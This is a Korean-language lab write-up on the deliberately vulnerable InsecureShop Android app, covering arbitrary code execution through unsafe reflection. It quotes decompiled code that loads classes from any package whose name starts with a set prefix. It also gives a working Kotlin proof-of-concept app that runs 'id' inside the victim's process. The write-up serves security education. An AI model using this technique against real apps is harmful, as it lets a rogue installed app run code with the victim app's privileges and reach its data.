# [InsecureShop] 4. Arbitrary Code Execution (임의 코드 실행)

- **취약점 유형:** Arbitrary Code Execution
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-470 (Unsafe Reflection)

---

## 1. Description (문제 개요)

> Arbitrary Code Execution via third-party package contexts.

서드파티 패키지의 Context를 통해 공격자가 임의의 코드를 실행할 수 있습니다.

## 2. 분석 및 풀이 과정

### 서드파티 패키지 컨텍스트 분석

>
>
> - **서드파티 패키지와 Context란?**
>     - **서드파티 패키지**
>
>         먼저 Package는 `package="com.insecureshop"`를 말합니다.
>         (앱을 구분하는 고유 이름)
>
>
>         따라서 여기서는 InsecureShop 외부의 다른 앱 패키지를 의미합니다.
>
>     - **Context**
>
>         Android 앱이 리소스, 저장소, 시스템 기능 등에 접근할 수 있도록 여러 메서드를 제공하는 객체입니다.
>         앱 코드가 어떤 앱의 리소스나 저장 공간을 사용하고 어떤 기능에 접근하는지 알려주는 역할을 합니다.
>
>         예) 앱이 안드로이드 시스템에 기능을 요청할 때 사용하는 연결 창구와 같습니다.
>
>         문자열, 이미지 리소스, 앱 전용 디렉터리, 시스템 서비스, 다른 액티비티 등을 사용할 때 Context가 사용될 수 있습니다.
>

![image.png](images/image.png)

서드파티 패키지 컨텍스트의 개념을 확인하기 위해 [Android Developer](https://developer.android.com/reference/android/content/Context#CONTEXT_INCLUDE_CODE) 문서를 참조했습니다.

![image.png](images/image_1.png)

- `CONTEXT_INCLUDE_CODE`는 `0x01`이고, 해당 패키지의 코드를 로드할 수 있는 플래그입니다.
- `CONTEXT_IGNORE_SECURITY`는 `0x02` 이고, 이 Context를 로드할 때 보안 제한을 무시하도록 요청합니다.

그리고 공통적으로 `createPackageContext()` 플래그를 사용하는 것을 알 수 있습니다.

이를 통해서 해당 문제는 `createPackageContext()` 플래그를 찾아야 함을 알 수 있습니다.

따라서 해당 플래그를 검색합니다.

![image.png](images/image_2.png)

해당 플래그를 검색하니 `LoginActivity`로 들어가짐을 확인할 수 있고, 자세한 코드는 아래와 같습니다.

### LoginActivity

```java
for (PackageInfo info : getPackageManager().getInstalledPackages(0)) {
    String packageName = info.packageName;
    Intrinsics.checkExpressionValueIsNotNull(packageName, "packageName");
    if (StringsKt.startsWith$default(packageName, "com.insecureshopapp", false, 2, (Object) null)) {
        try {
            Context packageContext = createPackageContext(packageName, 3);
            Intrinsics.checkExpressionValueIsNotNull(packageContext, "packageContext");
            Object value = packageContext.getClassLoader().loadClass("com.insecureshopapp.MainInterface").getMethod("getInstance", Context.class).invoke(null, this);
            Intrinsics.checkExpressionValueIsNotNull(value, "packageContext.classLoad…      .invoke(null, this)");
            Log.d("object_value", value.toString());
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}
Toast.makeText(getApplicationContext(), "Invalid username and password", 1).show();
```

해당 for문은 먼저 `LoginActivity()`의 `onLogin` 메서드를 확인하면 알 수 있듯이 **로그인이 실패했을 때**의 코드입니다.

- **`for (PackageInfo info : getPackageManager().getInstalledPackages(0)) {`**
    
    Android에서 현재 앱의 `PackageManager` 객체를 가져옵니다 (`getPackageManager()`). (`PackageManager`는 설치된 패키지 정보를 조회할 수 있게 해주는 관리자 객체입니다.)
    
    앞에서 얻은 `packageManager`에게 설치된 패키지 정보 목록을 요청합니다. 이때 `0`은 상세정보가 필요 없다는 뜻입니다(`getInstalledPackages(0)`)
    
    그리고 for문으로 해당 목록을 처음부터 끝까지 검사(반복)합니다.
    
    예를 들어 설치된 패키지 목록이 다음과 같다면,
    
    ```
    [
        Chrome의 PackageInfo,
        YouTube의 PackageInfo,
        InsecureShop의 PackageInfo
    ]
    
    1번째 반복: info = Chrome의 PackageInfo
    2번째 반복: info = YouTube의 PackageInfo
    3번째 반복: info = InsecureShop의 PackageInfo
    ```
    
    이런 식으로 됩니다. 쉽게 말해서 패키지 목록에 있는 것을 하나씩 꺼내서 info에 넣는다고 생각하면 됩니다.
    
- **`String packageName = info.packageName;`**
    
    앞서 info에 들어간 packageName을 `packageName`에 저장합니다.
    
- **`Intrinsics.checkExpressionValueIsNotNull(packageName, "packageName");`**
    
    packageName 값이 없으면 예외를 발생시킵니다.
    
- **`if (StringsKt.startsWith$default(packageName, "com.insecureshopapp", false, 2, (Object) null)) {`**
    
    packageName(패키지명)이 `com.insecureshopapp` 으로 시작하는지 확인하는 코드입니다.
    이때 false = 대소문자 구분 O, 뒷부분은 Kotlin의 기본 인자 처리를 위한 것이라 지금 코드 해석에는 신경 쓰지 않아도 됩니다.
    
    하지만 이 코드는 취약한 부분이 있는데 해당 문자열로 시작하는지만 검사합니다. 따라서 다음과 같은 패키지명도 다 조건이 만족합니다.
    
    ```
    com.insecureshopapp
    → 통과
    com.insecureshopapp.demo
    → 통과
    com.insecureshopapp.attacker
    → 통과
    com.insecureshopapplication
    → 통과
    com.example.insecureshopapp
    → 통과 X
    ```
    
    이후 해당 검사 조건이 만족할 경우 `try { }` 코드를 실행합니다.
    

- **`Context packageContext = createPackageContext(packageName, 3);`**
    
    앞서 처음 검색할 때 확인했던 `createPackageContext`입니다.
    `createPackageContext(String packageName, int flags)`는 지정한 패키지에 접근하기 위한 `Context` 객체를 생성합니다.
    `packageName`에는 현재 `for`문에서 검사 중이고, `"com.insecureshopapp"`으로 시작한다는 조건을 통과한 패키지 이름이 들어갑니다.
    
    두 번째 인자인 `3`은 다음 플래그들을 비트 OR 연산한 값입니다.
    
    앞서 설명한 대로 `CONTEXT_INCLUDE_CODE`는 `0x01`로 해당 패키지의 코드를 로드할 수 있는 플래그이고,
             `CONTEXT_IGNORE_SECURITY`는 `0x02` 이고, 이 Context를 로드할 때 보안 제한을 무시하도록 요청합니다.
    
    해당 부분의 두 플래그를 합한 값입니다. `1 | 2 == 3` (01 | 10 → 11 연산 생각하면 됩니다)
    
    ```
    Context.CONTEXT_INCLUDE_CODE     // 0x01
    Context.CONTEXT_IGNORE_SECURITY  // 0x02
    ---
    01
    10
    ── OR
    11  → 10진수 3
    ```
    
    따라서 조건을 통과한 외부 패키지의 코드를 로드할 수 있도록 포함하고(0x01), 관련 보안 제한을 무시하도록 요청(0x02)하여 그 패키지에 접근할 수 있는 Context를 생성합니다.
    
    그리고 그 결과를 `packageContext`에 저장합니다. 이때 코드 자체가 저장되는 것은 아니고 접근이 가능해집니다.
    
- **`Object value = packageContext.getClassLoader().loadClass("com.insecureshopapp.MainInterface").getMethod("getInstance", Context.class).invoke(null, this);`**
    1. 위에서의 `packageContext`가 `ClassLoader`(외부 APK 클래스를 불러올 수 있습니다)를 가져옵니다.
    2. 그 외부 apk에서 `com.insecureshopapp.MainInterface`라는 클래스를 찾아서 로드합니다.
        
        이때 현재 패키지가 `com.insecureshop.POC`처럼 되어 있어도 전체 이름은 여전히 `com.insecureshopapp.MainInterface`입니다.
        
    3. 2번에서 로드한 `com.insecureshopapp.MainInterface` 클래스에서 뒷 구문 조건의 메서드를 받습니다.
        
        메서드 이름이 `getInstance`.
        `Context.class`는 실제 Context 값이 아니라 찾는 메서드의 매개변수 타입입니다.
        
    4. 그 다음 찾은 `getInstance(Context)` 메서드를 실행합니다.
        - `null`은 메서드를 호출할 대상 객체입니다. 이 코드는 `static` 메서드 호출을 기대하는 형태입니다.
            
            null → static 메서드이므로 실행할 객체가 따로 필요 없습니다.
            
        - `this`는 `getInstance()`에 전달할 실제 인자로, 현재 `LoginActivity` 객체입니다.
        
        따라서 외부 앱에서 찾은 `getInstance` 함수를 실행하면서, 현재 로그인 화면(`LoginActivity`)을 그 함수에 넘겨줍니다.
        
    5. 반환 타입을 알 수 없으므로 `Object` 객체로 받아 **value**에 저장합니다.

- **`Log.d("object_value", value.toString());`**
    
    `value` 객체를 문자열 형태로 변환한 뒤, `"object_value"`라는 태그로 디버그 로그에 출력합니다.
    
    ```
    예를 들어 value.toString()의 결과가 "Login Success"라면 로그값
    D/object_value: Login Success
    ```
    
- **`catch (Exception e) { throw new RuntimeException(e);`**
    
    try 구문 진행하면서 발생한 기존 예외 `e`들을 다시 새로운 RuntimeException에 집어 넣습니다.
    

- **`Toast.makeText(getApplicationContext(), "Invalid username and password", 1).show();`**
    
    `Toast`는 Android에서 화면에 잠깐 나타났다가 사라지는 알림 기능입니다.
    
    로그인에 실패하면 현재 앱 컨텍스트(`getApplicationContext()`)로 “Invalid username and password” 문구를 길게(`1` = `Toast.LENGTH_LONG`) 띄워 보여줍니다.
    

**취약한 부분들**은 다음과 같습니다.

1. 패키지명을 완전 일치가 아닌 `startsWith()`로 검사하기 때문에 `com.insecureshopapp.example` 같은 이름도 통과할 수 있습니다.
2. 대상 패키지의 코드를 포함하고 보안 제한을 무시하는 Context를 생성합니다.
3. 이 앱이 찾는 클래스 이름은 `com.insecureshopapp.MainInterface` 로 고정입니다.
4. 또한 앱이 찾는 메서드 규격도 그대로 나와있습니다.
    
    `getMethod("getInstance", Context.class).invoke(null, this);`
    
    메서드 이름은 `getInstance`입니다.
    매개변수는 `android.content.Context`입니다. (이유: 코드 상단에 `import android.content.Context;`가 되어 있어서 해당 코드의 `Context.class`는 `android.content.Context.class`입니다.)
    `getMethod()`는 public 메서드만 찾습니다. (이유: Java에서 `getMethod()`가 public 메서드만 찾도록 정의되어 있기 때문입니다.)
    null → static (`null`은 객체가 없다고 전달하는 것, `static`은 원래 객체가 필요 없는 메서드라는 뜻)
    

해당 취약한 부분들을 토대로 ex(exploit) 앱을 제작했습니다.

### Exploit

Android Studio에서 앱을 제작했습니다.

앱의 패키지명은 `com.insecureshopapp.poc`이며, 이 패키지명은 InsecureShop의 `startsWith("com.insecureshopapp")` 검사를 통과합니다.

`MainActivity.kt`는 앱 설치를 확인하는 화면입니다. 실제로 InsecureShop이 불러와 실행하는 코드는 별도로 만든 `com.insecureshopapp.MainInterface`에 작성했습니다.

```kotlin
package com.insecureshopapp

import android.content.Context
import android.util.Log
import android.widget.Toast

object MainInterface {
    @JvmStatic
    fun getInstance(context: Context): String {
        val result = try {
            val process = ProcessBuilder("id").redirectErrorStream(true).start()
            val output = process.inputStream.bufferedReader()
                .use { it.readText().trim() }
            val exitCode = process.waitFor()
            "${context.packageName}: id -> $output (exit=$exitCode)"
        } catch (error: Exception) {
            Log.e("INSECURE04_POC", "id 실행 실패", error)
            "${context.packageName}: id 실행 실패: ${error.message}"
        }

        Log.e("INSECURE04_POC", result)
        Toast.makeText(context, result, Toast.LENGTH_LONG).show()
        return result
    }
}
```

메서드 안에서는 Android의 `id` 명령을 실행하고 그 결과를 로그로 남깁니다.

PoC 앱을 빌드해 InsecureShop과 같은 기기에 설치한 뒤, InsecureShop에서 아이디 `wronguser`, 비밀번호 `wrongpass`로 로그인합니다.
로그인 실패 분기에서 PoC 메서드가 호출되는지 logcat으로 확인합니다.

![image.png](images/image_3.png)

`10-22 15:20:51.510  6687  6687 E INSECURE04_POC: com.insecureshop: id -> uid=10066(u0_a66) gid=10066(u0_a66) groups=10066(u0_a66),3003(inet),9997(everybody),20066(u0_a66_cache),50066(all_a66) (exit=0)`

id 명령어가 실행된 것을 확인할 수 있습니다.

![image.png](images/image_4.png)

확인해보면 id가 일치하는 것을 확인할 수 있습니다.

## 3. Impact (파급효과)

**실제로 가능한 것**

- ACE, 공격 앱의 `id` 명령이 InsecureShop 프로세스에서 실행됩니다.
- 설치된 외부 앱이 InsecureShop 권한으로 임의 코드를 실행할 수 있음을 확인했습니다.

**추가로 가능할 수 있는 것**

- InsecureShop 내부 파일이나 로그인 정보에 접근·변조할 수 있습니다.

## 4. 회고

- `createPackageContext()`로 외부 APK의 코드를 불러오는 과정을 이해했습니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)
